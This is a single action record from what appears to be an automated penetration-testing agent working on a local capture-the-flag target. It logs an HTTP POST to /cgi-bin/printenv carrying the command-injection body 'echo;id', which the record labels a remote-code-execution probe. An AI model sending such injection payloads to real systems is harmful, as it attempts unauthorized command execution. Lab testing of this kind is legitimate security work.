# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 期望200+环境变量或命令回显，或确认500是否因方法/参数导致","directly_call_identifier":"probe_cgi_printenv_post_rce","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"no","keyword":"flag","method":"POST","packet":"POST /cgi-bin/printenv HTTP/1.1\nHost: 127.0.0.1:32835\nContent-Type: application/x-www-form-urlencoded\nConnection: close\nContent-Length: 9\n\necho;id\n","redirect-times":0,"show-request":"yes","timeout":10},"next_movements":[{"id":"probe_cgi_500_rce","op":"doing"}]}
```

